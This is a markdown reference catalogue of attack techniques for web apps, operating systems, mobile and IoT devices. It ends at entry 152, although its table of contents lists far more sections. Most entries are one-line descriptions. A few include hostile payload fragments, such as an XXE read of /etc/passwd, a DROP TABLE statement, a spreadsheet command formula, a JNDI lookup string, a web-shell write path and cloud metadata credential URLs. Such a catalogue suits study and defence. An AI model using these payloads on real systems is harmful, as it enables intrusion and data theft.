# UNIVERSAL CYBERSECURITY ATTACK ENCYCLOPEDIA (OMNIVERSE EDITION)
### The Complete, Exhaustive Index of Attack Patterns, Vectors, Exploitation Mechanisms, and Vulnerability Classes Across ALL Global Technologies, Devices, Operating Systems, Protocols, and Hardware Surfaces

**Codified Framework Alignment:**
- **MITRE CAPEC™:** Common Attack Pattern Enumeration and Classification (550+ Patterns)
- **CWE™:** Common Weakness Enumeration (940+ Weakness Types)
- **MITRE ATT&CK® for Enterprise:** 14 Tactics, 196 Techniques, 411 Sub-techniques
- **MITRE ATT&CK® for Mobile:** 12 Tactics, 102 Techniques (Android, iOS)
- **MITRE ATT&CK® for ICS (Industrial Control Systems):** 12 Tactics, 81 Techniques
- **OWASP® Standards:** WSTG v5, API Security Top 10, LLM Top 10, Mobile Top 10
- **Automotive & Avionics:** ISO/SAE 21434, DO-326A, CAN Bus, ARINC 429
- **Telecommunications:** 3GPP 5G Security Standards, GSMA Fraud and Security (FASG)
- **Hardware & Silicon:** Common Weakness Enumeration for Hardware (CWE-Hardware)

---

## MASTER TABLE OF CONTENTS

- [1. Universal Threat Modeling & Foundational Abstractions](#1-universal-threat-modeling--foundational-abstractions)
- [2. DOMAIN 1: Web Applications, APIs & Cloud Infrastructures](#2-domain-1-web-applications-apis--cloud-infrastructures)
- [3. DOMAIN 2: Desktop & Server Operating Systems (Windows, Linux, macOS, BSD)](#3-domain-2-desktop--server-operating-systems-windows-linux-macos-bsd)
- [4. DOMAIN 3: Mobile Devices & Mobile Operating Systems (Android & iOS)](#4-domain-3-mobile-devices--mobile-operating-systems-android--ios)
- [5. DOMAIN 4: Internet of Things (IoT), Embedded Systems & Smart Devices](#5-domain-4-internet-of-things-iot-embedded-systems--smart-devices)
- [6. DOMAIN 5: Operational Technology (OT), SCADA & Industrial Control Systems (ICS)](#6-domain-5-operational-technology-ot-scada--industrial-control-systems-ics)
- [7. DOMAIN 6: Automotive, Avionics, Maritime & Transportation Technologies](#7-domain-6-automotive-avionics-maritime--transportation-technologies)
- [8. DOMAIN 7: Telecommunications, Cellular (2G/3G/4G/5G), RF & Wireless Networks](#8-domain-7-telecommunications-cellular-2g3g4g5g-rf--wireless-networks)
- [9. DOMAIN 8: Satellite, Space Systems & Aerospace Ground Links](#9-domain-8-satellite-space-systems--aerospace-ground-links)
- [10. DOMAIN 9: Hardware, Silicon, Microarchitecture & Physical Glitching](#10-domain-9-hardware-silicon-microarchitecture--physical-glitching)
- [11. DOMAIN 10: Firmware, BIOS/UEFI, Bootloaders & Hardware Root-of-Trust](#11-domain-10-firmware-biosuefi-bootloaders--hardware-root-of-trust)
- [12. DOMAIN 11: Virtualization, Hypervisors, Containers & Confidential Computing](#12-domain-11-virtualization-hypervisors-containers--confidential-computing)
- [13. DOMAIN 12: Enterprise Identity, Active Directory & Hybrid Cloud IAM](#13-domain-12-enterprise-identity-active-directory--hybrid-cloud-iam)
- [14. DOMAIN 13: Cryptography, Key Exchange & Post-Quantum Threat Vectors](#14-domain-13-cryptography-key-exchange--post-quantum-threat-vectors)
- [15. DOMAIN 14: Artificial Intelligence, Machine Learning & Generative AI Systems](#15-domain-14-artificial-intelligence-machine-learning--generative-ai-systems)
- [16. DOMAIN 15: Software Supply Chain, DevOps, CI/CD & Build Pipelines](#16-domain-15-software-supply-chain-devops-cicd--build-pipelines)
- [17. DOMAIN 16: Human Engineering, Physical Infiltration & Hardware Drops](#17-domain-16-human-engineering-physical-infiltration--hardware-drops)
- [18. UNIVERSAL MASTER MATRIX: Cross-Domain Attack & Defense Mapping](#18-universal-master-matrix-cross-domain-attack--defense-mapping)
- [PART V: Cloud-Native, Blockchain, Privacy, Language Runtimes & Emerging Surfaces](#part-v-cloud-native-blockchain-privacy-language-runtimes--emerging-surfaces)
  - [DOMAIN 23: Cloud-Native, Kubernetes & Serverless Architecture Flaws (Entries 351-372)](#domain-23-cloud-native-kubernetes--serverless-architecture-flaws-entries-351-372)
  - [DOMAIN 24: Blockchain, Smart Contracts & Web3 DeFi Flaws (Entries 373-390)](#domain-24-blockchain-smart-contracts--web3-defi-flaws-entries-373-390)
  - [DOMAIN 25: Privacy, Data Protection & Regulatory Governance Flaws (Entries 391-404)](#domain-25-privacy-data-protection--regulatory-governance-flaws-entries-391-404)
  - [DOMAIN 26: Programming Language Runtime, Type-System & Framework Internals (Entries 405-426)](#domain-26-programming-language-runtime-type-system--framework-internals-entries-405-426)
  - [DOMAIN 27: Database, Search, Messaging & Cache Engine Flaws (Entries 427-440)](#domain-27-database-search-messaging--cache-engine-flaws-entries-427-440)
  - [DOMAIN 28: Emerging Compute — AI Agents/MCP, Spatial XR, Robotics & PQC Migration (Entries 441-452)](#domain-28-emerging-compute--ai-agentsmcp-spatial-xr-robotics--pqc-migration-entries-441-452)
  - [DOMAIN 1 ADDENDUM: Extended Web, API & Browser Protocol Flaws (Entries 453-474)](#domain-1-addendum-extended-web-api--browser-protocol-flaws-entries-453-474)
  - [DOMAIN 2 ADDENDUM: .NET, JVM & Modern Desktop Ecosystem Flaws (Entries 475-486)](#domain-2-addendum-net-jvm--modern-desktop-ecosystem-flaws-entries-475-486)
  - [SYSTEMIC, RESOURCE EXHAUSTION, LIFECYCLE, RPC & SUPPLY-HANDOFF ADDENDUM (Entries 487-508)](#systemic-resource-exhaustion-lifecycle-rpc--supply-handoff-addendum-entries-487-508)
  - [EXTENDED DESIGN, TIMING, CURRENCY, INFRASTRUCTURE & MULTI-CHAIN ADDENDUM (Entries 509-532)](#extended-design-timing-currency-infrastructure--multi-chain-addendum-entries-509-532)
- [19. CONTINUOUS VULNERABILITY DISCOVERY & CATALOG EXPANSION METHODOLOGY](#19-continuous-vulnerability-discovery--catalog-expansion-methodology)

---


# 1. Universal Threat Modeling & Foundational Abstractions

### The Universal Attack Invariant
Across every technology ever created—from a 1970s mainframe, an enterprise web service, a modern iPhone, an industrial water filtration PLC, an automotive CAN bus, to a low-Earth-orbit satellite—security fails when one of the following fundamental invariants is violated:

1. **Interpreter Confusion:** Machine instructions and untrusted user data occupy the same communication stream without an immutable boundary (SQLi, Command Injection, Memory Overflows, CAN frame injection).
2. **State Desynchronization:** Two connected systems, proxies, or processes possess conflicting models of the current state of communication (HTTP Request Smuggling, Cache Deception, Race Conditions, TCP desynchronization).
3. **Identity & Authorization Decoupling:** The assumption that access to a capability, token, or session guarantees the identity and legitimate intention of the caller (BOLA/IDOR, Pass-the-Hash, CSRF, Token Replay, Relay attacks).
4. **Physical & Environmental Divergence:** Software systems assume physical hardware operates in an ideal mathematical environment; attackers perturb physics (voltage, heat, clock frequency, radiation, electromagnetic emanations) to force computation errors (Fault injection, Rowhammer, Spectre, Side-channels).

---


# 2. DOMAIN 1: Web Applications, APIs & Cloud Infrastructures

Web applications, REST/GraphQL APIs, microservices, and multi-cloud architectures form the primary internet-facing perimeter of the modern digital economy.

### 2.1 Injection & Language Interpreter Attacks
1. **In-Band / Classic SQL Injection (CWE-89 / CAPEC-66):** Unsanitized input concatenated into SQL statements reflecting database data directly in HTTP responses.
2. **Error-Based SQL Injection:** Inducing database runtime errors (`EXTRACTVALUE`, `CONVERT`, `CAST`) to leak schema data in error output.
3. **UNION-Based SQL Injection:** Combining primary query results with unauthorized secondary tables via `UNION SELECT` expressions.
4. **Blind Boolean-Based SQL Injection:** Inferring data bit-by-bit through observed differences in page content (True vs False HTTP responses).
5. **Blind Time-Based SQL Injection:** Exfiltrating data by injecting conditional execution sleep routines (`pg_sleep()`, `WAITFOR DELAY`).
6. **Out-of-Band (OAST) SQL Injection:** Forcing the database engine to initiate outbound DNS or HTTP requests containing exfiltrated data (`UTL_HTTP`, `LOAD_FILE()`, `xp_dirtree`).
7. **Second-Order SQL Injection:** Storing an injection payload in a persistent database column that executes during subsequent trusted internal query operations.
8. **Stacked Queries SQL Injection:** Executing multiple distinct SQL statements separated by semicolons (`SELECT * FROM items; DROP TABLE logs;`).
9. **NoSQL Operator Injection (MongoDB, CouchDB) (CWE-943):** Injecting JSON query operators (`$ne`, `$gt`, `$in`, `$regex`, `$where`) to bypass authentication or extract collections.
10. **NoSQL Server-Side JavaScript Injection:** Executing arbitrary JavaScript inside database engines via the `$where` query clause.
11. **OS Command Injection (CWE-78 / CAPEC-88):** Appending shell metacharacters (`;`, `|`, `&&`, `
`, `` ` ``) to system execution APIs.
12. **Blind OS Command Injection:** Inferring command execution via DNS query logging (`nslookup`) or timed system delays (`sleep 10`).
13. **Command Argument Injection (CWE-88):** Injecting flag parameters into legitimate system utilities (`--output=/var/www/shell.php` to `curl`).
14. **Server-Side Template Injection (SSTI) (CWE-1336):** Code execution via template rendering engines (Jinja2, Twig, FreeMarker, Velocity, Thymeleaf, Pug, Smarty).
15. **XML External Entity (XXE) Local File Disclosure (CWE-611 / CAPEC-228):** Using external file DTD entities (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary local files.
16. **Blind / Out-of-Band XXE via Parameter Entities:** Exfiltrating file contents via parameter entities triggering external HTTP/DNS callbacks.
17. **XXE to Server-Side Request Forgery:** Utilizing XML entities to query cloud metadata instances or internal microservices.
18. **Billion Laughs / XML Entity Expansion DoS (CWE-776):** Recursive entity nesting causing exponential memory expansion and server exhaustion.
19. **XPath & XQuery Injection (CWE-643):** Manipulating XML query syntax to bypass authentication or dump XML document trees.
20. **LDAP Filter Injection (CWE-90 / CAPEC-136):** Injecting boolean logic (`*`, `)(|`, `&`) into directory queries to bypass authentication and dump user directories.
21. **Server-Side Code Injection (Eval Injection) (CWE-94):** Passing input directly to runtime code execution sinks (`eval()`, `exec()`, `assert()`).
22. **Expression Language (EL) & OGNL Injection:** Code execution via Spring SpEL, Apache Struts OGNL, or Java Unified Expression Language.
23. **JNDI Injection & Log4Shell (CWE-117 / CVE-2021-44228):** Injecting `${jndi:ldap://...}` strings into logging sinks, triggering arbitrary remote class loading.
24. **CRLF Injection & HTTP Response Splitting (CWE-113 / CAPEC-34):** Injecting `%0D%0A` to forge HTTP headers, poison caches, or set arbitrary cookies.
25. **CSV / Formula / Dynamic Data Exchange Injection (CWE-1236):** Injecting dynamic spreadsheet formulas (`=cmd|'/C calc'!A0`) into exportable text that executes in Microsoft Excel or LibreOffice.
26. **Server-Side Prototype Pollution to RCE (Node.js) (CWE-1321):** Polluting `Object.prototype` to achieve RCE via `child_process.fork` environmental pollution or template AST injection.
27. **Insecure Java Deserialization (CWE-502):** Replaying forged binary gadget chains (ysoserial CommonsCollections, Spring) into `ObjectInputStream.readObject()`.
28. **Insecure Python Deserialization:** Exploiting `pickle.loads()`, `PyYAML.load()`, or `shelve` by overriding the `__reduce__` method to run shell commands.
29. **Insecure PHP Object Injection:** Exploiting `unserialize()` by triggering magic methods (`__wakeup`, `__destruct`, `__toString`) in Property-Oriented Programming (POP) chains.
30. **Insecure .NET Deserialization:** Exploiting `BinaryFormatter`, `ObjectStateFormatter`, or `Json.NET` (with `TypeNameHandling` enabled) to execute system commands.
31. **File Upload Web Shell Execution (CWE-434):** Uploading executable scripts (`.php`, `.jsp`, `.aspx`, `.phtml`, `.phar`) with deceptive headers or double extensions (`shell.php.jpg`).
32. **Zip Slip Archive Path Traversal (CWE-29):** Uploading archives containing filenames with directory traversal sequences (`../../../../var/www/shell.php`).

### 2.2 Client-Side, Browser Engine & DOM Exploitation
33. **Stored (Persistent) Cross-Site Scripting (XSS) (CWE-79 / CAPEC-592):** Malicious JavaScript persistently saved in database records and executed in victim browsers upon retrieval.
34. **Reflected Cross-Site Scripting:** Immediate reflection of unsanitized script payloads via URL parameters or HTTP request headers.
35. **DOM-Based Cross-Site Scripting:** Exploiting data flows from untrusted DOM sources (`location.search`, `document.referrer`) to dangerous execution sinks (`eval()`, `innerHTML`, `document.write()`).
36. **Blind Cross-Site Scripting:** Script payloads executing exclusively in privileged back-office, administrative, or ticketing environments.
37. **Mutation XSS (mXSS):** Script execution occurring when browser DOM parsers mutate and re-serialize sanitized HTML markup containing edge-case tags.
38. **Client-Side Prototype Pollution (CWE-1321):** Polluting `Object.prototype` via recursive merge, query string parameters, or JSON parsers to bypass sanitizers and achieve XSS.
39. **Clickjacking & UI Redressing (CWE-1021 / CAPEC-103):** Embedding target web applications inside transparent `<iframe>` elements to hijack user clicks for unauthorized actions.
40. **DOM Clobbering via Named HTML Elements:** Overwriting global script variables and DOM objects by injecting named HTML elements (`<form id="config"><input name="url" value="...">`).
41. **Cross-Site Script Inclusion (XSSI):** Reading sensitive JSON data cross-origin via dynamic `<script>` inclusions that leak data through global variable assignments.
42. **Cross-Site Leaks (XS-Leaks):** Inferring private data via browser side-channels:
    - Navigation timing comparisons.
    - Error event listeners (`onload` vs `onerror`).
    - Frame counting (`window.length`).
    - Scroll-to-text fragment leakage (`#:~:text=value`).
    - Connection pool exhaustion & socket starvation.
    - Cross-origin cache probing.

### 2.3 Authentication, Session & Access Control Flaws
43. **Credential Stuffing (CAPEC-600):** Automated replay of billions of leaked credentials using headless browser farms and rotating residential proxies.
44. **Password Spraying (CAPEC-565):** Testing single, high-probability passwords across millions of known enterprise user accounts to bypass account lockout mechanisms.
45. **Multi-Factor Authentication (MFA) Push Fatigue:** Flooding target employees with continuous push approval requests to provoke accidental authorization.
46. **MFA One-Time Password (OTP) Race Conditions:** Submitting brute-forced OTP attempts in parallel batches before counter-invalidation locks engage.
47. **Adversary-in-the-Middle (AiTM) Phishing Proxies:** Reverse-proxy phishing frameworks (Evilginx2) proxying live sessions to harvest authenticated session cookies post-MFA.
48. **JSON Web Token (JWT) Algorithm Confusion (CWE-347):** Changing `alg` from asymmetric `RS256` to symmetric `HS256`, signing the forged token using the target's public key as the shared HMAC secret.
49. **JWT None Algorithm Exploitation:** Stripping signatures and setting `"alg": "none"` or case variants (`"None"`).
50. **JWT Header Injection (jwk, jku, kid Traversal):** Injecting attacker public keys or pointing key set URLs to attacker-controlled infrastructure.
51. **SAML XML Signature Wrapping (XSW 1-8):** Modifying the internal structure of SAML assertions by injecting forged unsigned assertion trees while preserving the original signed block.
52. **Golden SAML Attack:** Forging SAML identity assertions across enterprise identity providers using stolen AD FS private token-signing certificates.
53. **OAuth 2.0 Missing State Parameter & CSRF Account Linking:** Linking target accounts to attacker third-party profiles due to absent or unvalidated `state` tokens.
54. **OAuth 2.0 Redirect URI Validation Bypasses:** Bypassing `redirect_uri` validation through open redirects or wildcard regexes to steal authorization codes.
55. **Insecure Direct Object Reference (IDOR / BOLA) (CWE-639 / CAPEC-1):** Altering database IDs, GUIDs, or usernames in request parameters to access unauthorized data records.
56. **Broken Function-Level Authorization (BFLA) (CWE-285):** Direct invocation of administrative endpoints by non-privileged accounts (`/api/v1/users/export_all`).
57. **Cross-Site Request Forgery (CSRF) (CWE-352 / CAPEC-62):** Executing unauthorized state-changing requests via forged cross-origin HTML forms using an authenticated user's browser credentials.

### 2.4 HTTP Desynchronization, Cloud & API Attacks
58. **HTTP Request Smuggling (CL.TE) (CWE-444):** Front-end reverse proxy processes `Content-Length`, back-end server processes `Transfer-Encoding`.
59. **HTTP Request Smuggling (TE.CL):** Front-end reverse proxy processes `Transfer-Encoding`, back-end server processes `Content-Length`.
60. **HTTP/2 to HTTP/1.1 Downgrade Smuggling (H2.CL / H2.TE):** Exploiting translation discrepancies when frontend HTTP/2 requests are rewritten to HTTP/1.1 for internal microservices.
61. **HTTP/2 Continuation Flood (CVE-2024-27983):** Flooding web servers with endless sequences of `CONTINUATION` frames lacking the `END_HEADERS` flag, locking CPU cores in memory reassembly loops.
62. **HTTP/2 Rapid Reset (CVE-2023-44487):** Issuing streams of concurrent requests immediately canceled via `RST_STREAM` frames, overwhelming server CPU state machines.
63. **Web Cache Poisoning via Unkeyed Headers:** Injecting malicious payloads via unkeyed headers (`X-Forwarded-Host`, `X-Original-URL`) to store poisoned responses in CDN caches.
64. **Web Cache Deception:** Appending static file extensions (`/profile.css`) to authenticated endpoints, tricking CDNs into caching private user data publicly.
65. **Server-Side Request Forgery (SSRF) to Cloud IMDS (CWE-918):**
    - AWS IMDSv1 extraction: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
    - Google Cloud Metadata: `http://metadata.google.internal/computeMetadata/v1/`
    - Azure Instance Metadata: `http://169.254.169.254/metadata/instance`
66. **SSRF Protocol Smuggling via Alternative URI Schemes:** Utilizing `gopher://` or `dict://` to send raw binary commands to internal Redis, Memcached, or SMTP daemons.
67. **GraphQL Deeply Nested Query DoS:** Inducing server crashes via recursive circular queries (`user { posts { author { posts { ... } } } }`).
68. **GraphQL Batching Mutation Attacks:** Executing hundreds of sensitive mutations (such as OTP guesses) inside a single HTTP payload to circumvent rate limiters.
69. **Subdomain Takeover (CAPEC-538):** Hijacking dangling DNS `CNAME` records pointing to decommissioned third-party cloud endpoints (AWS S3, GitHub Pages, Azure Traffic Manager).

---


# 3. DOMAIN 2: Desktop & Server Operating Systems (Windows, Linux, macOS, BSD)

Desktop applications and host operating systems execute native machine instructions, interact directly with kernel syscalls, allocate virtual memory, and process local filesystem objects.

### 3.1 Low-Level Memory Corruption & Binary Exploits (CWE-119 Family)
70. **Stack-Based Buffer Overflow (CWE-121 / CAPEC-100):** Overwriting adjacent stack memory to hijack the saved frame pointer (EBP/RBP) and return address (EIP/RIP).
71. **Heap-Based Buffer Overflow (CWE-122 / CAPEC-92):** Overwriting adjacent heap chunks to corrupt metadata structures (chunk sizes, flags, forward/backward pointers).
72. **Use-After-Free (UAF) (CWE-416 / CAPEC-684):** Accessing deallocated heap memory; exploited by spraying the heap to replace the freed chunk with forged object structures containing malicious vtables.
73. **Double Free (CWE-415):** Calling `free()` twice on the same memory pointer to induce circular bin linking and arbitrary chunk allocations.
74. **Format String Vulnerability (CWE-134 / CAPEC-135):** Passing untrusted input to formatting routines (`printf`, `syslog`), using `%x` to leak memory and `%n` to write arbitrary data.
75. **Integer Overflow & Underflow (CWE-190 / CWE-191):** Arithmetic wraparound causing calculation of small buffer allocations followed by massive memory copy operations.
76. **Out-of-Bounds (OOB) Read (CWE-125):** Reading past buffer boundaries to leak memory layouts, stack canaries, and cryptographic keys.
77. **Out-of-Bounds (OOB) Write (CWE-787):** Writing past buffer limits to corrupt function pointers, array indices, or local variables.
78. **Type Confusion (CWE-843):** Allocating memory as one structure and accessing it as another, leading to unauthorized method executions and memory corruption.
79. **Null Pointer Dereference (CWE-476):** Triggering application crashes or kernel execution by referencing memory addresses near zero.

### 3.2 Advanced Heap Exploitation Primitives (glibc, Windows Heap)
80. **Tcache Poisoning (glibc):** Overwriting the `next` pointer of a single-linked thread cache chunk to force subsequent `malloc()` calls to return arbitrary memory addresses.
81. **Fastbin Attack:** Corrupting the `fd` pointer of freed fastbin chunks to allocate arbitrary memory blocks over target function pointers.
82. **Unsorted Bin Attack:** Corrupting the `bk` pointer in unsorted bin chunks to write a large pointer value (the unsorted bin address) to an arbitrary target location (such as `_IO_list_all`).
83. **House of Force:** Overwriting the wilderness chunk (top chunk) size header with `0xFFFFFFFFFFFFFFFF` to service arbitrary memory allocations anywhere in virtual address space.
84. **House of Spirit:** Constructing fake chunk metadata on the stack or in the data segment and passing its pointer to `free()`, making it available for subsequent allocations.
85. **House of Orange:** Exploiting `malloc` failures when the top chunk size is corrupted, forcing `_IO_flush_all_lockp` execution to invoke arbitrary virtual method tables.
86. **Windows Segment Heap Exploitation:** Corrupting backend Low Fragmentation Heap (LFH) metadata structures and VirtualAlloc allocations on modern Windows 10/11 platforms.

### 3.3 Exploit Mitigation Bypasses (ASLR, DEP/NX, CFI)
87. **Data Execution Prevention (DEP / NX) Bypass via ROP:** Chaining code fragments ending in `RET` instructions (Return-Oriented Programming) to invoke `VirtualProtect` or `mprotect`.
88. **Jump-Oriented Programming (JOP):** Chaining assembly instructions ending in indirect jumps (`JMP [reg]`) through a dispatcher gadget to bypass call-stack monitoring.
89. **Sigreturn-Oriented Programming (SROP):** Faking a signal frame on the stack and calling `rt_sigreturn` to overwrite all processor registers simultaneously.
90. **Address Space Layout Randomization (ASLR) Bypass:** Utilizing memory disclosure vulnerabilities to read known binary pointers and calculate base module offsets.
91. **Stack Canary / Cookie Bypass:** Leaking the canary value via format strings or out-of-bounds reads, or overwriting exception handlers prior to canary verification.
92. **Structured Exception Handling (SEH) Overwrite:** Corrupting Windows stack-based SEH chain records to redirect control flow when an exception triggers.
93. **Control Flow Guard (CFG) / Control Flow Integrity (CFI) Bypass:** Hijacking execution flow by jumping to uninstrumented binary modules, abusing coarse-grained indirect call targets, or overwriting non-protected function return addresses.

### 3.4 Process Injection, Code Hollowing & Execution Hijacking (MITRE T1055)
94. **Classic DLL Injection (T1055.001):** Calling `VirtualAllocEx`, `WriteProcessMemory`, and `CreateRemoteThread` targeting `LoadLibraryA`.
95. **Process Hollowing (RunPE) (T1055.012):** Spawning a legitimate process suspended, unmapping its original executable sections (`NtUnmapViewOfSection`), mapping malicious binary code, and resuming the thread.
96. **Process Doppelgänging:** Exploiting Windows Transactional NTFS (TxF) to modify executable code within an uncommitted transaction, launching a process from it, and rolling back the transaction.
97. **Process Herpaderping:** Overwriting the underlying binary file on disk after mapping it into memory but before process thread execution begins, evading AV/EDR file scanning.
98. **Process Ghosting:** Creating a file with delete-pending status, writing payload code, creating an image section, deleting the file from disk, and executing the process from the memory section.
99. **Reflective DLL Injection:** Loading a DLL entirely from memory without invoking the native operating system loader (`LoadLibrary`) or writing the library to disk.
100. **Thread Execution Hijacking (T1055.003):** Suspending an existing thread in a running process and altering its register context (`SetThreadContext`) to point `EIP/RIP` to injected shellcode.
101. **APC Early Bird Injection (QueueUserAPC):** Queueing malicious code to the APC queue of a newly initialized suspended thread prior to the initialization of security hooks.
102. **AtomBombing:** Writing malicious shellcode into the global Windows Atom Table and using APCs to force a target process to read and execute it.
103. **Module Stomping / DLL Hollowing:** Overwriting the executable memory section of an already loaded legitimate DLL with malicious shellcode to hide the memory region's true backing.
104. **Process Mockingjay:** Exploiting legitimate digitally signed third-party DLLs that possess default read-write-execute (`RWX`) sections to execute shellcode without allocating new memory regions.
105. **PoolParty Process Injection:** Abusing Windows user-mode thread pool worker factories, I/O completion ports, timers, and wait objects to execute arbitrary code across process boundaries.
106. **Threadless Injection:** Overwriting memory hooks on standard API calls in target processes that naturally execute during normal operation, bypassing thread creation telemetry.
107. **Linux ptrace Process Injection:** Attaching to a running process using `PTRACE_ATTACH`, writing shellcode into its memory space via `PTRACE_POKETEXT`, and updating registers using `PTRACE_SETREGS`.
108. **Linux /proc/$PID/mem Injection:** Writing shellcode directly into target process memory via the `/proc/$PID/mem` interface after acquiring process tracing handles.
109. **macOS task_for_pid Mach Injection:** Obtaining a target process's Mach task port to allocate virtual memory (`mach_vm_allocate`) and launch remote execution threads (`thread_create_running`).

### 3.5 Local Privilege Escalation & Persistence (Windows, Linux, macOS)
110. **Windows Unquoted Service Path (CWE-428 / T1574.009):** Exploiting unquoted paths containing spaces to execute rogue binaries.
111. **Windows Token Impersonation (Potato Exploits):** Abusing `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` via local DCOM/RPC listener reflection (*JuicyPotato, PrintSpoofer, GodPotato*).
112. **Windows Named Pipe Client Impersonation:** Forcing elevated system services to connect to a local named pipe and invoking `ImpersonateNamedPipeClient`.
113. **Windows AlwaysInstallElevated Policy Abuse:** Executing crafted Microsoft Installer (`.msi`) files with elevated system rights.
114. **Windows COM Hijacking (T1546.015):** Registering custom CLSID entries in `HKCU` that override missing system-wide COM registrations in `HKLM`.
115. **Linux SUID / SGID Binary Exploitation (GTFOBins):** Executing arbitrary root commands through misconfigured binaries possessing the SUID bit (`chmod u+s`).
116. **Linux Polkit / Pkexec Memory Corruption (PwnKit - CVE-2021-4034):** Exploiting out-of-bounds argument reads in `pkexec` to execute code as root without authentication.
117. **Linux Dirty COW (CVE-2016-5195):** Exploiting a race condition in the Linux kernel copy-on-write (COW) breakage to overwrite read-only files.
118. **Linux Dirty Pipe (CVE-2022-0847):** Overwriting data in arbitrary read-only files by abusing uninitialized flags in Linux kernel pipe buffers.
119. **Linux User Namespace Sandbox Breakout (`CLONE_NEWUSER`):** Leveraging unprivileged user namespaces to access vulnerable, unhardened kernel attack surfaces.
120. **macOS Privileged Helper Tool Authorization Flaws:** Exploiting root-level daemons managed by `launchd` that execute client instructions without verifying client authorization via XPC.
121. **macOS Transparency, Consent, and Control (TCC) Bypasses:** Circumventing macOS privacy protections (camera, microphone, full-disk access) via symlinks, synthetic mouse events, or IPC manipulation.

### 3.6 Hybrid Desktop Framework Attacks (Electron & CEF)
122. **Node.js Integration Exploitation (`nodeIntegration: true`):** Gaining full operating system command execution by triggering an XSS bug inside an Electron renderer window that has Node integration enabled.
123. **Context Isolation Bypass (`contextIsolation: false`):** Modifying prototype properties of shared JavaScript contexts between client content and Node.js execution threads.
124. **Insecure Preload Script Bridge Exposure:** Exposing dangerous native Node APIs (`fs`, `child_process`) onto the client `window` object via insecure `contextBridge` mappings.
125. **Navigation & External Window Hijacking:** Failure to implement `will-navigate` or `setWindowOpenHandler` event listeners, allowing untrusted external websites to load with Electron host privileges.
126. **Remote Debugging Port Exploitation:** Launching hybrid desktop applications with `--remote-debugging-port`, allowing any local process to connect to Chromium DevTools and execute arbitrary code.

---


# 4. DOMAIN 3: Mobile Devices & Mobile Operating Systems (Android & iOS)

Mobile devices utilize specialized hardware security chips, strict application sandboxing, permission-based IPC mechanisms, and proprietary app signing ecosystems.

### 4.1 Android Operating System Attacks
127. **Intent Injection & Intent Spoofing (CWE-927):** Forcing exported Android components (Activities, Services, Broadcast Receivers) to execute unauthorized privileged actions via crafted implicit Intents.
128. **Insecure Exported Content Provider Exploitation:** Reading or mutating private application databases (SQLite) due to `android:exported="true"` lacking explicit read/write permissions.
129. **Android Broadcast Receiver Hijacking:** Intercepting sensitive broadcast Intents containing SMS, geographic location, or one-time tokens.
130. **PendingIntent Hijacking & Mutable PendingIntents:** Tampering with base mutable PendingIntents passed to third-party apps to hijack the sender's identity.
131. **Deep Link / App Link Hijacking:** Registering conflicting URL scheme handlers (`myapp://`) to steal OAuth tokens or trigger sensitive internal activities.
132. **Overlay Attacks & Cloak and Dagger (Accessibility Service Abuse):** Displaying deceptive transparent windows over legitimate banking or authentication applications to capture keystrokes and credentials.
133. **Android Keystore & MasterKey Extraction:** Exploiting improper key storage modes (`KeyProperties.PURPOSE_DECRYPT` without user authentication requirements) or memory scraping post-decryption.
134. **Java Native Interface (JNI) Memory Corruption:** Exploiting C/C++ native shared libraries (`.so`) packaged within APKs via traditional buffer overflows or UAF flaws.
135. **Android Binder IPC Exploitation & Deserialization:** Corrupting parcelable objects passed across Android's Binder kernel driver (`/dev/binder`) to achieve local privilege escalation.
136. **APK Decompilation, Bytecode Tampering & Repackaging:** Using `apktool` and `dex2jar` to decompile Dalvik Executable (DEX) bytecode, patch security gates (e.g., certificate pinning, root detection), and re-sign rogue APKs.
137. **Dynamic Hooking with Frida & Xposed Framework:** Attaching dynamic instrumentation engines to running Android processes to hook native methods, bypass SSL pinning (`TrustManager`), and alter return values.

### 4.2 iOS Operating System Attacks
138. **Zero-Click iMessage Exploits (Pegasus / FORCEDENTRY - CVE-2021-30860):** Exploiting integer overflows in JBIG2 image parsing libraries embedded within CoreGraphics via iMessage to execute arbitrary code without user interaction.
139. **Bootrom Hardware Exploits (checkm8):** Exploiting unpatchable use-after-free vulnerabilities in the read-only USB DFU (Device Firmware Upgrade) bootrom of Apple A5 through A11 silicon chips.
140. **Pointer Authentication Code (PAC) Bypasses (PACMAN):** Bypassing ARM64e hardware cryptographic pointer authentication on Apple Silicon (A12+ / M-series) via microarchitectural speculative execution.
141. **Objective-C Runtime Method Swizzling:** Modifying the dispatch table of Objective-C classes at runtime to replace security verification methods (`validateSession`, `isDeviceJailbroken`) with benign stubs.
142. **Mach-O Binary Decryption & Class-Dump:** Stripping FairPlay DRM encryption from downloaded App Store binaries in memory to reconstruct complete class interfaces and headers.
143. **iOS Keychain Dumping:** Extracting stored passwords, auth tokens, and cryptographic keys from compromised devices using `SecItemCopyMatching` with entitlements.
144. **URL Scheme Hijacking on iOS:** Claiming custom URL schemes to intercept authentication redirects or deliver malformed arguments.
145. **Corellium Virtualized iOS Environment Attacks:** Conducting scalable automated fuzzing and kernel vulnerability research within hypervisor-emulated iOS firmware.

---


# 5. DOMAIN 4: Internet of Things (IoT), Embedded Systems & Smart Devices

Embedded devices operate under resource constraints, frequently run stripped-down Linux distributions (BusyBox, OpenWrt) or Real-Time Operating Systems (RTOS - FreeRTOS, Zephyr), and expose physical debug headers.

### 5.1 Physical Hardware Interface Attacks
146. **UART (Universal Asynchronous Receiver-Transmitter) Serial Console Hijacking:** Connecting to physical circuit board pinouts to access unauthenticated root bootloader (U-Boot) shells and kernel consoles.
147. **JTAG (Joint Test Action Group) Debugging & Memory Extraction:** Attaching hardware debuggers to JTAG test points to halt processor execution, read registers, and dump entire flash memory contents.
148. **SPI & I2C EEPROM / NOR Flash Desoldering & Dumping:** Directly connecting external flash programmers (CH341A, Bus Pirate) to onboard memory chips to extract proprietary firmware and hardcoded keys.
149. **SWD (Serial Wire Debug) Firmware Extraction:** Bypassing readout protection (RDP Level 1 on STM32 microcontrollers) via voltage glitching to read protected flash.

### 5.2 Embedded Firmware & OS Vulnerabilities
150. **SquashFS Firmware Extraction & Reverse Engineering:** Using `binwalk` to decompress proprietary firmware updates, uncovering hardcoded root credentials in `/etc/shadow`, private SSL keys, and debug scripts.
151. **Insecure Over-The-Air (OTA) Firmware Updates:** Intercepting unencrypted, unsigned firmware update binaries delivered over HTTP and flashing malicious firmware images.
152. **Mirai-Style Default Telnet/SSH Credential Brute-Forcing:** Automated scanning of public IPv4 space for exposed embedded devices running factory credentials (`root/admin`, `admin/1234`).
